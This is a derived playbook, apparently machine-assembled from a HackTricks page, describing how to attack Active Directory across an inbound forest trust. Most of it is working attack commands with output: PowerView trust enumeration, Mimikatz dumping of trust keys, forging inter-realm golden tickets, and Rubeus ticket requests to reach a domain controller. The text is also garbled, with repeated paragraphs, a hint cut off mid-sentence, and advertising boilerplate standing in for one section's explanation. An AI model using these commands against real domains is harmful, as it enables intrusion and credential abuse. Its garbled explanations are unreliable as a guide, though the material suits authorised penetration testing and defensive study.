# External Forest Domain - OneWay (Inbound) or bidirectional

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-532C7A77D9C86FCE`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/active-directory-methodology/external-forest-domain-oneway-inbound.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/external-forest-domain-oneway-inbound.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Unknown
**Difficulty:** 

## Description

First of all, you need to enumerate the trust: In the previous enumeration it was found that the user crossuser is inside the External Admins group who has Admin access inside the DC of the external domain.

## Concept

First of all, you need to enumerate the trust: In the previous enumeration it was found that the user crossuser is inside the External Admins group who has Admin access inside the DC of the external domain.

## Objective

Reproduce the documented solution for External Forest Domain - OneWay (Inbound) or bidirectional and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Initial Access
- Logging in
- SID History Abuse

## Phases

### enumeration: Enumeration

First of all, you need to enumerate the trust: In the previous enumeration it was found that the user crossuser is inside the External Admins group who has Admin access inside the DC of the external domain.

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM

# Get name of DC of the other domain
Get-DomainComputer -Domain domain.external -Properties DNSHostName
dnshostname
-----------
dc.domain.external

# Groups that contain users outside of its domain and return its members
Get-DomainForeignGroupMember -Domain domain.external
GroupDomain             : domain.external
GroupName               : Administrators
GroupDistinguishedName  : CN=Administrators,CN=Builtin,DC=domain,DC=external
MemberDomain            : domain.external
MemberName              : S-1-5-21-3263068140-2042698922-2891547269-1133
MemberDistinguishedName : CN=S-1-5-21-3263068140-2042698922-2891547269-1133,CN=ForeignSecurityPrincipals,DC=domain,
                          DC=external

# Get name of the principal in the current domain member of the cross-domain group
ConvertFrom-SID S-1-5-21-3263068140-2042698922-2891547269-1133
DEV\External Admins

# Get members of the cros-domain group
Get-DomainGroupMember -Identity "External Admins" | select MemberName
MemberName
----------
crossuser

# Lets list groups members
## Check how the "External Admins" is part of the Administrators group in that DC
Get-NetLocalGroupMember -ComputerName dc.domain.external
ComputerName : dc.domain.external
GroupName    : Administrators
MemberName   : SUB\External Admins
SID          : S-1-5-21-3263068140-2042698922-2891547269-1133
IsGroup      : True
IsDomain     : True

# You may also enumerate where foreign groups and/or users have been assigned
# local admin access via Restricted Group by enumerating the GPOs in the foreign domain.
```

### exploitation: Initial Access

If you couldn't find any special access of your user in the other domain, you can still go back to the AD Methodology and try to privesc from an unprivileged user (things like kerberoasting for example): You can use Powerview functions to enumerate the other domain using the -Domain param like in: {% content-ref url="./" %} . {% endcontent-ref %}

```bash
Get-DomainUser -SPN -Domain domain_name.local | select SamAccountName
```

### analysis: Logging in

Using a regular method with the credentials of the users who is has access to the external domain you should be able to access:

```bash
Enter-PSSession -ComputerName dc.external_domain.local -Credential domain\administrator
```

### analysis: SID History Abuse

You could also abuse SID History across a forest trust. If a user is migrated from one forest to another and SID Filtering is not enabled, it becomes possible to add a SID from the other forest, and this SID will be added to the user's token when authenticating across the trust. {% hint style="warning" %} As a reminder, you can get the signing key with You could sign with the trusted key a TGT impersonating the user of the current domain.

```bash
Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.domain.local
```

### analysis: SID History Abuse (command 2)

You could also abuse SID History across a forest trust. If a user is migrated from one forest to another and SID Filtering is not enabled, it becomes possible to add a SID from the other forest, and this SID will be added to the user's token when authenticating across the trust. {% hint style="warning" %} As a reminder, you can get the signing key with You could sign with the trusted key a TGT impersonating the user of the current domain.

```bash
# Get a TGT for the cross-domain privileged user to the other domain
Invoke-Mimikatz -Command '"kerberos::golden /user: /domain: /SID: /rc4: /target: /ticket:C:\path\save\ticket.kirbi"'

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.doamin.external /domain:dc.domain.external /dc:dc.domain.external /ticket:C:\path\save\ticket.kirbi /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### analysis: Full way impersonating the user

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Do you work in a cybersecurity company? Do you want to see your company advertised in HackTricks? or do you want to have access to the latest version of the PEASS or download HackTricks in PDF? Check the SUBSCRIPTION PLANS! Discover The PEASS Family, our collection of exclusive NFTs Get the official PEASS & HackTricks swag Join the 💬 Discord group or the telegram group or follow me on Twitter 🐦@carlospolopm. Share

```bash
# Get a TGT of the user with cross-domain permissions
Rubeus.exe asktgt /user:crossuser /domain:sub.domain.local /aes256:70a673fa756d60241bd74ca64498701dbb0ef9c5fa3a93fe4918910691647d80 /opsec /nowrap

# Get a TGT from the current domain for the target domain for the user
Rubeus.exe asktgs /service:krbtgt/domain.external /domain:sub.domain.local /dc:dc.sub.domain.local /ticket:doIFdD[...snip...]MuSU8= /nowrap

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.doamin.external /domain:dc.domain.external /dc:dc.domain.external /ticket:doIFMT[...snip...]5BTA== /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/active-directory-methodology/external-forest-domain-oneway-inbound.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/external-forest-domain-oneway-inbound.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
